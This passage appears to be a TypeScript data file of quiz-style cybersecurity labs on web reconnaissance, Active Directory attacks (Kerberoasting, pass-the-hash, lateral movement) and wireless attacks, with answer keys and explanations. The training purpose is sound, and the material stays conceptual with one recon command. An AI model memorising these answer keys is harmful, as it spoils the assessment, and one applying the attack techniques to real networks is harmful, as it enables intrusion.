        type: 'code-vuln',
        prompt:
          'A web app stores passwords as MD5 hashes with no salt. What is the primary weakness?',
        options: [
          {
            id: 'a',
            label: 'MD5 is fast to compute and unsalted, making cracking trivial',
          },
          { id: 'b', label: 'MD5 uses symmetric encryption' },
          { id: 'c', label: 'MD5 hashes are reversible' },
          { id: 'd', label: 'MD5 does not produce a fixed-length output' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'MD5 is designed to be fast — which is exactly what you do NOT want for password storage. Combined with no salt, attackers can use precomputed tables or high-speed GPU cracking. Passwords should use slow, salted algorithms like bcrypt, scrypt, or Argon2.',
      },
    ],
  },
  {
    id: 'c10',
    title: 'Web Application Recon',
    description:
      'Master reconnaissance techniques for web apps: subdomain enumeration, directory brute-forcing, and fingerprinting technologies before a pentest.',
    category: 'Web Security',
    difficulty: 'Easy',
    estimatedTime: '25 min',
    skills: ['Gobuster', 'Subdomains', 'Tech Fingerprinting'],
    tools: ['Gobuster', 'Subfinder', 'Wappalyzer'],
    objectives: [
      'Understand the role of reconnaissance in a web pentest',
      'Use directory brute-forcing to find hidden paths',
      'Enumerate subdomains to expand the attack surface',
      'Identify technologies used by a target application',
    ],
    instructions: [
      'Each task covers a reconnaissance technique or tool.',
      'Select the correct command, approach, or interpretation.',
      'Explanations describe how each recon method works.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c10-t1',
        type: 'command-select',
        prompt:
          'Which Gobuster command brute-forces directories on https://target.com using a wordlist?',
        options: [
          { id: 'a', label: 'gobuster dir -u https://target.com -w wordlist.txt' },
          { id: 'b', label: 'gobuster dns -d target.com -w wordlist.txt' },
          { id: 'c', label: 'gobuster vhost -u target.com -w wordlist.txt' },
          { id: 'd', label: 'gobuster scan -t target.com -w wordlist.txt' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'gobuster dir mode brute-forces directories and files on a web server using the provided URL (-u) and wordlist (-w). It reports paths that return a valid HTTP response.',
      },
      {
        id: 'c10-t2',
        type: 'multiple-choice',
        prompt:
          'What is the purpose of subdomain enumeration during reconnaissance?',
        options: [
          { id: 'a', label: 'To find the IP address of the main domain' },
          {
            id: 'b',
            label: 'To discover additional attack surfaces beyond the main domain',
          },
          { id: 'c', label: 'To crack passwords on the target' },
          { id: 'd', label: 'To scan for open ports' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'Subdomains often host development, staging, or internal applications that may have weaker security. Enumerating them expands the attack surface and reveals potential entry points that the main domain does not expose.',
      },
      {
        id: 'c10-t3',
        type: 'log-analysis',
        prompt:
          'A Wappalyzer scan on target.com detects jQuery 1.12, Apache 2.2, and PHP 5.6. What is the most significant security concern?',
        options: [
          { id: 'a', label: 'jQuery is a JavaScript library and always safe' },
          {
            id: 'b',
            label: 'All three are end-of-life versions with known vulnerabilities',
          },
          { id: 'c', label: 'Apache cannot serve PHP applications' },
          { id: 'd', label: 'The scan results are unreliable' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'jQuery 1.12, Apache 2.2, and PHP 5.6 are all end-of-life and no longer receive security patches. Each has known CVEs. This information guides which exploits and attack paths to prioritize during the assessment.',
      },
      {
        id: 'c10-t4',
        type: 'match-mitigation',
        prompt:
          'Which HTTP header can reveal the server software and version, and should be obscured in production?',
        options: [
          { id: 'a', label: 'Server header' },
          { id: 'b', label: 'Content-Type header' },
          { id: 'c', label: 'Accept-Encoding header' },
          { id: 'd', label: 'Cache-Control header' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'The Server header (e.g., Server: Apache/2.2.15) reveals the web server software and version. This helps attackers fingerprint the target and find relevant exploits. It should be obscured or removed in production configurations.',
      },
    ],
  },
  {
    id: 'c11',
    title: 'Active Directory Attacks',
    description:
      'Understand Kerberoasting, pass-the-hash, and lateral movement techniques used against Active Directory environments in enterprise networks.',
    category: 'System Security',
    difficulty: 'Hard',
    estimatedTime: '1h 20m',
    skills: ['Kerberoasting', 'Pass-the-Hash', 'BloodHound'],
    tools: ['Impacket', 'Rubeus', 'BloodHound', 'Mimikatz'],
    objectives: [
      'Understand how Kerberoasting extracts service account credentials',
      'Recognize pass-the-hash and how it bypasses password requirements',
      'Map attack paths in Active Directory using BloodHound',
      'Identify mitigations for common AD attack techniques',
    ],
    instructions: [
      'Each task covers an Active Directory attack or defense.',
      'Select the correct technique, tool, or mitigation.',
      'Explanations describe how each AD attack works in enterprise environments.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c11-t1',
        type: 'multiple-choice',
        prompt:
          'What does a Kerberoasting attack target?',
        options: [
          { id: 'a', label: 'NTLM password hashes cached in memory' },
          {
            id: 'b',
            label: 'Service tickets (TGS) encrypted with a service account password hash',
          },
          { id: 'c', label: 'The krbtgt account in the domain controller' },
          { id: 'd', label: 'Group Policy Objects' },
        ],
        correctOptionId: 'b',
        points: 40,
        explanation:
          'Kerberoasting requests TGS service tickets for SPN-enabled service accounts. These tickets are encrypted with the service account password hash. The attacker extracts the tickets offline and cracks them to recover the password.',
      },
      {
        id: 'c11-t2',
        type: 'command-select',
        prompt:
          'Which tool is used to map Active Directory attack paths by visualizing trust relationships and permissions?',
        options: [
          { id: 'a', label: 'BloodHound' },
          { id: 'b', label: 'Wireshark' },
          { id: 'c', label: 'Nmap' },
          { id: 'd', label: 'Metasploit' },
        ],
        correctOptionId: 'a',
        points: 40,
        explanation:
          'BloodHound collects data about AD users, groups, sessions, and permissions, then visualizes them as a graph. Attackers use it to find the shortest path from a compromised user to Domain Admin, while defenders use it to identify and break those paths.',
      },
      {
        id: 'c11-t3',
        type: 'code-vuln',
        prompt:
          'In a pass-the-hash attack, what does the attacker use instead of a plaintext password to authenticate?',
        options: [
          { id: 'a', label: 'A stolen NTLM hash' },
          { id: 'b', label: 'A forged Kerberos golden ticket' },
          { id: 'c', label: 'A session cookie' },
          { id: 'd', label: 'A digital certificate' },
        ],
        correctOptionId: 'a',
        points: 40,
        explanation:
          'Pass-the-hash uses a stolen NTLM password hash to authenticate as the user without knowing the plaintext password. NTLM authentication sends the hash, not the password, so the hash is sufficient. This is why credential dumping tools like Mimikatz are so dangerous.',
      },
      {
        id: 'c11-t4',
        type: 'match-mitigation',
        prompt:
          'Which mitigation most effectively prevents Kerberoasting?',
        options: [
          {
            id: 'a',
            label: 'Use strong, long passwords for service accounts (or use gMSA)',
          },
          { id: 'b', label: 'Disable NTLM authentication entirely' },
          { id: 'c', label: 'Rename the Administrator account' },
          { id: 'd', label: 'Enable Windows Firewall on workstations' },
        ],
        correctOptionId: 'a',
        points: 40,
        explanation:
          'Kerberoasting is an offline cracking attack — once the ticket is extracted, the attacker cracks the hash offline. The best defense is making the hash uncrackable: use long, random passwords for service accounts, or better, use Group Managed Service Accounts (gMSA) which rotate passwords automatically.',
      },
      {
        id: 'c11-t5',
        type: 'multiple-choice',
        prompt:
          'What is the purpose of lateral movement in an Active Directory attack?',
        options: [
          { id: 'a', label: 'To exfiltrate data to an external server' },
          {
            id: 'b',
            label: 'To move from one compromised system to another, escalating toward Domain Admin',
          },
          { id: 'c', label: 'To scan for vulnerabilities from outside the network' },
          { id: 'd', label: 'To encrypt files for ransom' },
        ],
        correctOptionId: 'b',
        points: 40,
        explanation:
          'Lateral movement is the process of using a foothold on one system to access others, gradually escalating privileges and reaching high-value targets like the Domain Controller. Tools like PsExec, WMI, and SMB are commonly used for this.',
      },
    ],
  },
  {
    id: 'c12',
    title: 'Wireless Security Basics',
    description:
      'Learn WPA2/WPA3 encryption, evil twin attacks, and how to secure wireless networks against common exploitation techniques used by attackers.',
    category: 'Network Security',
    difficulty: 'Medium',
    estimatedTime: '35 min',
    skills: ['WPA3', 'Evil Twin', 'Aircrack-ng'],
    tools: ['Aircrack-ng', 'Wireshark'],
    objectives: [
      'Understand WPA2 and WPA3 encryption differences',
      'Recognize evil twin and deauthentication attacks',
      'Identify weaknesses in wireless authentication',
      'Apply best practices for securing wireless networks',
    ],
    instructions: [
      'Each task covers a wireless security concept or attack scenario.',
      'Select the correct protocol, attack type, or defense.',
      'Explanations describe how wireless attacks and protections work.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c12-t1',
        type: 'multiple-choice',
        prompt:
          'What is the primary security improvement of WPA3 over WPA2 for personal networks?',
        options: [
          {
            id: 'a',
            label: 'WPA3 uses SAE which protects against offline dictionary attacks',
          },
          { id: 'b', label: 'WPA3 uses a longer pre-shared key' },
          { id: 'c', label: 'WPA3 disables SSID broadcasting' },
          { id: 'd', label: 'WPA3 encrypts the SSID' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'WPA3 replaces WPA2 PSK (which allows offline brute-force of captured handshakes) with Simultaneous Authentication of Equals (SAE). SAE requires interaction with the access point for each guess, making offline dictionary attacks impossible.',
      },
      {
        id: 'c12-t2',
        type: 'log-analysis',
        prompt:
          'A user connects to a Wi-Fi network named "CompanyGuest" but notices the BSSID is different from the legitimate access point and all traffic is being routed through a new gateway. What attack is likely occurring?',
        options: [
          { id: 'a', label: 'WPA2 downgrade attack' },
          { id: 'b', label: 'Evil twin access point attack' },
          { id: 'c', label: 'Bluejacking' },
          { id: 'd', label: 'DNS hijacking' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'An evil twin is a rogue access point that mimics a legitimate network name (SSID) but has a different BSSID (MAC address). It tricks users into connecting so the attacker can intercept traffic. Detecting it requires comparing the BSSID to the known legitimate AP.',
      },
      {
        id: 'c12-t3',
        type: 'command-select',
        prompt:
          'In aircrack-ng, which tool captures the WPA2 4-way handshake needed to attempt a dictionary attack?',
        options: [
          { id: 'a', label: 'airodump-ng' },
          { id: 'b', label: 'aireplay-ng' },
          { id: 'c', label: 'aircrack-ng' },
          { id: 'd', label: 'airmon-ng' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'airodump-ng captures raw wireless frames including the WPA2 4-way handshake. Once the handshake is captured, aircrack-ng can attempt an offline dictionary attack against it. aireplay-ng is used to force deauthentication to speed up handshake capture.',
      },
      {
        id: 'c12-t4',
        type: 'match-mitigation',
        prompt:
          'Which defense best protects against evil twin attacks in an enterprise environment?',
        options: [
          { id: 'a', label: 'Hiding the SSID' },
          { id: 'b', label: 'Using WPA3-Enterprise with certificate-based 802.1X authentication' },
          { id: 'c', label: 'Using a shorter pre-shared key' },
          { id: 'd', label: 'Disabling DHCP' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'WPA3-Enterprise with 802.1X and certificate-based authentication validates the access point identity using server certificates. Clients will not connect to a rogue AP that cannot present a valid certificate, effectively defeating evil twin attacks.',
      },
    ],
  },
];

export const categories = [
  'All',
  'Web Security',
  'Network Security',
  'Network Defense',
  'System Security',
  'Cryptography',
  'Social Engineering',
  'Binary Exploitation',
];
